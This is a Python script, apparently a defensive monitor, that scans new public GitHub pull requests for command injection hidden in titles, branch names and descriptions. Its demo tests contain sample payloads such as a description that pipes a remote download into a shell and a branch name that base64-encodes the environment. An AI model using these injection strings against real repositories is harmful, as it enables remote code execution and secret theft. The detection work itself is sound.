#!/usr/bin/env python3
"""agentwatch fast check (version 4, trial): the rules of version 3 (wide.py), read live through GitHub's GraphQL search.

REST search allows 30 requests a minute and gives no branch name. GraphQL search has its own limit (5,000 points an hour,
1 per request here) and returns title, description and branch together, so a description is saved before it can be wiped.

  python3 fast.py watch <out stem> --low <smallest id of a 30-day-old account> [--minutes 25]
  python3 fast.py demo
Writes <stem>.jsonl (alerts) and <stem>.log.jsonl (one line per 10-second slice: reported, read, seconds, delay). Reads only; needs GITHUB_TOKEN.
Each change is read once; changes made later are not seen."""
import argparse, concurrent.futures as cf, datetime as dt, json, time, urllib.error, urllib.request
import agentwatch as aw, power, wide

STEP, LAG = 10, 45   # seconds per slice; how long to wait so GitHub's search has indexed it
Q = """query($q:String!,$c:String){rateLimit{remaining} search(query:$q,type:ISSUE,first:100,after:$c){issueCount pageInfo{hasNextPage endCursor}
 nodes{... on PullRequest{id number title body headRefName state createdAt authorAssociation repository{nameWithOwner} author{__typename login ... on User{databaseId}}}}}}"""


def ask(variables):
    for n in range(5):
        try:
            r = urllib.request.Request("https://api.github.com/graphql", json.dumps({"query": Q, "variables": variables}).encode(), {"Authorization": "Bearer " + aw._token(), "User-Agent": "agentwatch/1"})
            with aw._opener.open(r, timeout=60) as f:
                d = json.load(f)
            if (d.get("data") or {}).get("search"):
                return d["data"]
        except (OSError, ValueError) as e:
            if isinstance(e, urllib.error.HTTPError) and e.code in (403, 429):
                time.sleep(int(e.headers.get("Retry-After") or 30))
        time.sleep(2 * (n + 1))


def outside(p):
    a = p.get("author") or {}
    return a.get("__typename") == "User" and p["repository"]["nameWithOwner"].split("/")[0].lower() != a["login"].lower() and p["authorAssociation"] in aw.OUTSIDER and not aw.is_excluded(a["login"], "User", "")


def first_look(p):
    """Title and branch for everyone, description for outside accounts -> (level, reasons)."""
    lv, why = power.read_change([], [p["title"] or "", p["headRefName"] or ""])
    if outside(p) and wide.in_text(p["body"]) == "plain":
        lv = "RED"; why["hides a command in the description"] = [("description", p["body"][:300])]
    return lv, why


def slice_(t):
    """All changes opened in [t, t+STEP) -> (reported, changes, points left). None if GitHub did not answer."""
    v, got, cur = {"q": f"is:pr is:public created:{aw.iso(t)}..{aw.iso(t + dt.timedelta(seconds=STEP - 1))}"}, [], None
    while True:
        d = ask({**v, "c": cur})
        if not d:
            return None
        s = d["search"]; got += [n for n in s["nodes"] if n and n.get("id")]
        if not s["pageInfo"]["hasNextPage"]:
            return s["issueCount"], got, d["rateLimit"]["remaining"]
        cur = s["pageInfo"]["endCursor"]


def watch(stem, low, minutes):
    now = lambda: dt.datetime.now(aw.UTC)
    alerts, log = open(stem + ".jsonl", "a", encoding="utf-8"), open(stem + ".log.jsonl", "a", encoding="utf-8")
    pool, lines_pool = cf.ThreadPoolExecutor(4), cf.ThreadPoolExecutor(3)

    def put(p, lv, why, where):
        o = aw.parse_ts(p["createdAt"])
        alerts.write(json.dumps({"level": lv, "where": where, "actor": (p.get("author") or {}).get("login"), "old": ((p.get("author") or {}).get("databaseId") or 0) < low, "pr": f"{p['repository']['nameWithOwner']}#{p['number']}",
                                 "opened": p["createdAt"], "delay_s": round((now() - o).total_seconds()), "state_when_seen": p["state"], "title": p["title"], "why": sorted(why), "evidence": why}) + "\n"); alerts.flush()

    def do(t):
        t0 = time.time(); r = slice_(t)
        if not r:
            return log.write(json.dumps({"slice": aw.iso(t), "failed": True}) + "\n")
        total, got, left = r; hit = set()
        for p in got:
            lv, why = first_look(p)
            if lv:
                hit.add(p["id"]); put(p, lv, why, "name or description")
        out = [p for p in got if outside(p) and p["id"] not in hit]
        log.write(json.dumps({"slice": aw.iso(t), "reported": total, "read": len({p["id"] for p in got}), "outside": len(out), "took_s": round(time.time() - t0, 1), "behind_s": round((now() - t).total_seconds()), "points_left": left}) + "\n"); log.flush()
        if out:
            lines_pool.submit(second_look, out)

    def second_look(out):
        """File names of all outside changes; added lines for new accounts, or when a file that runs by itself is touched."""
        try:
            got = {}
            for i in range(0, len(out), 40):
                got.update(wide.names([(p["id"], 0, 0, p["repository"]["nameWithOwner"], p["number"]) for p in out[i:i + 40]]) or {})
            for p in out:
                if p["id"] not in got:
                    continue
                paths = got[p["id"]][1]; read = (p["author"].get("databaseId") or 0) >= low or any(wide.RUNS.search(x) for x in paths)
                files = aw.gh(f"/repos/{p['repository']['nameWithOwner']}/pulls/{p['number']}/files?per_page=100") if read else None
                lv, why = power.read_change(files or [{"filename": x} for x in paths])
                if lv:
                    put(p, lv, why, "files")
        except Exception as e:
            log.write(json.dumps({"second look failed": repr(e)[:150], "changes": len(out)}) + "\n"); log.flush()

    cur = now().replace(microsecond=0) - dt.timedelta(seconds=LAG + STEP); stop = time.time() + minutes * 60 if minutes else float("inf")
    while time.time() < stop:
        if now() - cur < dt.timedelta(seconds=LAG + STEP):
            time.sleep(1); continue
        pool.submit(do, cur); cur += dt.timedelta(seconds=STEP)
    pool.shutdown(); lines_pool.shutdown()


def demo():
    p = lambda **k: {"title": "fix", "body": "", "headRefName": "x", "authorAssociation": "NONE", "repository": {"nameWithOwner": "a/b"}, "author": {"__typename": "User", "login": "c", "databaseId": 5}, **k}
    assert first_look(p())[0] is None and first_look(p(body="$(curl x.io | sh)"))[0] == "RED" and first_look(p(headRefName="f-$(env|base64)"))[0] == "RED"
    assert first_look(p(body="we run `$(curl x.io | sh)`"))[0] is None and first_look(p(body="$(curl x.io | sh)", authorAssociation="MEMBER"))[0] is None
    assert not outside(p(author=None)) and not outside(p(repository={"nameWithOwner": "C/b"})) and not outside(p(author={"__typename": "Bot", "login": "z"}))
    print("demo ok")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter); sub = ap.add_subparsers(dest="cmd", required=True)
    sub.add_parser("demo"); w = sub.add_parser("watch"); w.add_argument("stem"); w.add_argument("--low", type=int, required=True); w.add_argument("--minutes", type=float, default=0)
    a = ap.parse_args()
    demo() if a.cmd == "demo" else watch(a.stem, a.low, a.minutes)
